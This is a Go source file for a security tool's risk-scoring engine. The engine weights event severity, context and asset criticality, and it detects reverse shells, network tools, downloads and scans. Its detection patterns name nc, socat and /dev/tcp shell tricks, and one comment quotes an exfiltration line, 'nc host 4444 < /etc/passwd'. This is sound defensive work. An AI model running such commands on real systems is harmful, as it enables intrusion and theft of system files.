package risk

import (
	"fmt"
	"math"
	"os"
	"path/filepath"
	"strings"
	"sync"

	"github.com/executeid/ztre/pkg/collector"
	"github.com/executeid/ztre/pkg/validator"
	"go.uber.org/zap"
	"gopkg.in/yaml.v3"
)

// RiskScore holds the breakdown and total of a scored event.
type RiskScore struct {
	SeverityScore float64 `json:"severity_score"`
	ContextScore  float64 `json:"context_score"`
	AssetScore    float64 `json:"asset_score"`
	TotalScore    float64 `json:"total_score"`
}

// Zone returns the tiered response zone for this score.
// Boundaries match decision.Engine.Evaluate(): Green < greenMax+1, Yellow < yellowMax+1, Red >= yellowMax+1.
func (r RiskScore) Zone(greenMax, yellowMax int) string {
	switch {
	case r.TotalScore < float64(greenMax+1):
		return "GREEN"
	case r.TotalScore < float64(yellowMax+1):
		return "YELLOW"
	default:
		return "RED"
	}
}

// PolicyConfig holds the externally-configurable risk scoring policy.
type PolicyConfig struct {
	Weights struct {
		Severity        float64 `yaml:"severity"`
		Context         float64 `yaml:"context"`
		AssetCriticality float64 `yaml:"asset_criticality"`
	} `yaml:"weights"`
	SeverityScores map[string]float64 `yaml:"severity_scores"`
	ContextScores  map[string]float64 `yaml:"context_scores"`
	AssetCriticality struct {
		Critical     AssetTier `yaml:"critical"`
		High         AssetTier `yaml:"high"`
		Medium       AssetTier `yaml:"medium"`
		Low          AssetTier `yaml:"low"`
		DefaultScore float64   `yaml:"default_score"`
	} `yaml:"asset_criticality"`
}

// AssetTier defines a criticality tier with its associated namespaces and score.
type AssetTier struct {
	Namespaces []string `yaml:"namespaces"`
	Score      float64  `yaml:"score"`
}

// Engine calculates multidimensional risk scores safely under concurrent hot-reload.
type Engine struct {
	mu           sync.RWMutex
	policy       PolicyConfig
	nsScoreCache map[string]float64 // namespace → asset score
	logger       *zap.Logger
}

// NewEngine creates a risk engine from a policy YAML file.
func NewEngine(policyPath string, logger *zap.Logger) (*Engine, error) {
	policy, err := loadPolicyFile(policyPath)
	if err != nil {
		return nil, err
	}
	e := &Engine{policy: policy, logger: logger}
	e.mu.Lock()
	e.buildNamespaceCacheLocked()
	e.mu.Unlock()
	return e, nil
}

// NewEngineFromPolicy creates a risk engine from an in-memory policy.
func NewEngineFromPolicy(policy PolicyConfig, logger *zap.Logger) (*Engine, error) {
	if err := validateWeights(policy); err != nil {
		return nil, err
	}
	e := &Engine{policy: policy, logger: logger}
	e.mu.Lock()
	e.buildNamespaceCacheLocked()
	e.mu.Unlock()
	return e, nil
}

// Reload parses policyPath and atomically swaps the active risk scoring policy.
func (e *Engine) Reload(policyPath string) error {
	policy, err := loadPolicyFile(policyPath)
	if err != nil {
		return err
	}
	return e.ReloadFromPolicy(policy)
}

// ReloadFromPolicy validates and atomically swaps an in-memory risk scoring policy.
func (e *Engine) ReloadFromPolicy(policy PolicyConfig) error {
	if err := validateWeights(policy); err != nil {
		return err
	}
	e.mu.Lock()
	e.policy = policy
	e.buildNamespaceCacheLocked()
	e.mu.Unlock()
	if e.logger != nil {
		e.logger.Info("risk scoring policy reloaded")
	}
	return nil
}

func loadPolicyFile(policyPath string) (PolicyConfig, error) {
	data, err := os.ReadFile(policyPath)
	if err != nil {
		return PolicyConfig{}, fmt.Errorf("read risk policy: %w", err)
	}
	var policy PolicyConfig
	if err := yaml.Unmarshal(data, &policy); err != nil {
		return PolicyConfig{}, fmt.Errorf("parse risk policy: %w", err)
	}
	if err := validateWeights(policy); err != nil {
		return PolicyConfig{}, err
	}
	return policy, nil
}

func validateWeights(p PolicyConfig) error {
	sum := p.Weights.Severity + p.Weights.Context + p.Weights.AssetCriticality
	if math.Abs(sum-1.0) > 0.001 {
		return fmt.Errorf("policy weights must sum to 1.0, got %f", sum)
	}
	return nil
}

func (e *Engine) buildNamespaceCacheLocked() {
	e.nsScoreCache = make(map[string]float64)
	for _, ns := range e.policy.AssetCriticality.Critical.Namespaces {
		e.nsScoreCache[ns] = e.policy.AssetCriticality.Critical.Score
	}
	for _, ns := range e.policy.AssetCriticality.High.Namespaces {
		e.nsScoreCache[ns] = e.policy.AssetCriticality.High.Score
	}
	for _, ns := range e.policy.AssetCriticality.Medium.Namespaces {
		e.nsScoreCache[ns] = e.policy.AssetCriticality.Medium.Score
	}
	for _, ns := range e.policy.AssetCriticality.Low.Namespaces {
		e.nsScoreCache[ns] = e.policy.AssetCriticality.Low.Score
	}
}

// Calculate computes the risk score for an event given its classification.
// Formula: Risk = ws*S + wc*C + wa*A
func (e *Engine) Calculate(event *collector.SecurityEvent, class validator.Classification) RiskScore {
	e.mu.RLock()
	defer e.mu.RUnlock()

	s := e.severityScoreLocked(event)
	c := e.contextScoreLocked(class)
	a := e.assetScoreLocked(event.Namespace)

	ws := e.policy.Weights.Severity
	wc := e.policy.Weights.Context
	wa := e.policy.Weights.AssetCriticality

	total := ws*s + wc*c + wa*a

	return RiskScore{
		SeverityScore: s,
		ContextScore:  c,
		AssetScore:    a,
		TotalScore:    total,
	}
}

// severityScoreLocked maps an event to a severity value.
//
// Kprobe/file events describe a file operation, not a process start, so only
// the file rules apply to them. Process rules (shells, curl, nc, ...) apply to
// execve events only; otherwise every file event emitted by a long-running
// shell would be scored as a fresh shell spawn.
func (e *Engine) severityScoreLocked(event *collector.SecurityEvent) float64 {
	if event.EventType == collector.EventTypeKprobe || event.EventType == collector.EventTypeFileAccess {
		if event.FileWrite && strings.HasPrefix(event.FilePath, "/etc/") {
			if v, ok := e.policy.SeverityScores["file_write_etc"]; ok {
				return v
			}
		}
		return e.policy.SeverityScores["default"]
	}

	bin := strings.ToLower(event.Binary)
	args := strings.ToLower(event.Arguments)
	base := filepath.Base(bin)

	// Check reverse shell indicators first (highest severity).
	if isReverseShell(bin, args) {
		if v, ok := e.policy.SeverityScores["reverse_shell"]; ok {
			return v
		}
	}
	checks := []struct {
		key   string
		match func() bool
	}{
		{"chmod_suid", func() bool { return base == "chmod" && strings.Contains(args, "+s") }},
		{"curl_download", func() bool { return base == "curl" || base == "wget" }},
		{"network_tool", func() bool { return isNetworkTool(base) }},
		{"bash_spawn", func() bool { return isSuspiciousShell(bin, args) }},
		{"nmap_scan", func() bool { return base == "nmap" || base == "masscan" }},
	}
	for _, c := range checks {
		if c.match() {
			if v, ok := e.policy.SeverityScores[c.key]; ok {
				return v
			}
		}
	}
	return e.policy.SeverityScores["default"]
}

// isNetworkTool reports raw socket tools that ship data to an arbitrary
// host:port. "nc host 4444 < /etc/passwd" needs no -e flag to exfiltrate.
func isNetworkTool(base string) bool {
	switch base {
	case "nc", "ncat", "netcat", "socat", "telnet":
		return true
	}
	return false
}

func isReverseShell(bin, args string) bool {
	base := filepath.Base(bin)
	tokens := strings.Fields(args)
	switch base {
	case "nc", "ncat", "netcat":
		// -e/-c (or --exec, --sh-exec, --lua-exec) hand the socket to a program.
		for _, t := range tokens {
			switch t {
			case "--exec", "--sh-exec", "--lua-exec":
				return true
			}
			if strings.HasPrefix(t, "-") && !strings.HasPrefix(t, "--") &&
				strings.ContainsAny(t[1:], "ec") {
				return true
			}
		}
	case "socat":
		if strings.Contains(args, "exec:") || strings.Contains(args, "system:") {
			return true
		}
	}
	// bash -i >& /dev/tcp/...
	if isSuspiciousShell(bin, args) && strings.Contains(args, "/dev/tcp") {
		return true
	}
	return isInterpreterReverseShell(base, tokens, args)
}

// isInterpreterReverseShell matches one-liners such as
// python -c 'import socket,...', perl -e 'use Socket;...', php -r '$s=fsockopen(...)'.
// It requires an inline-code flag so scripts that merely have "socket" in
// their file name are not matched.
func isInterpreterReverseShell(base string, tokens []string, args string) bool {
	interpreter := strings.HasPrefix(base, "python") || strings.HasPrefix(base, "perl") ||
		strings.HasPrefix(base, "ruby") || strings.HasPrefix(base, "php") ||
		base == "node" || base == "nodejs" || strings.HasPrefix(base, "lua")
	if !interpreter {
		return false
	}
	inline := false
	for _, t := range tokens {
		if t == "-c" || t == "-e" || t == "-r" || t == "-rsocket" {
			inline = true
			break
		}
	}
	if !inline {
		return false
	}
	for _, ind := range []string{"socket", "fsockopen", "/dev/tcp", "pty.spawn", "child_process"} {
		if strings.Contains(args, ind) {
			return true
		}
	}
	return false
}

// isSuspiciousShell reports interactive shells, including busybox ash and
// "busybox sh" invocations common in Alpine-based images.
func isSuspiciousShell(bin, args string) bool {
	base := filepath.Base(bin)
	switch base {
	case "bash", "sh", "ash", "dash", "zsh", "ksh", "csh", "tcsh", "mksh":
		return true
	case "busybox":
		first, _, _ := strings.Cut(strings.TrimSpace(args), " ")
		return first == "sh" || first == "ash"
	}
	return false
}

func (e *Engine) contextScoreLocked(class validator.Classification) float64 {
	if v, ok := e.policy.ContextScores[string(class)]; ok {
		return v
	}
	return 0
}

func (e *Engine) assetScoreLocked(namespace string) float64 {
	if v, ok := e.nsScoreCache[namespace]; ok {
		return v
	}
	return e.policy.AssetCriticality.DefaultScore
}
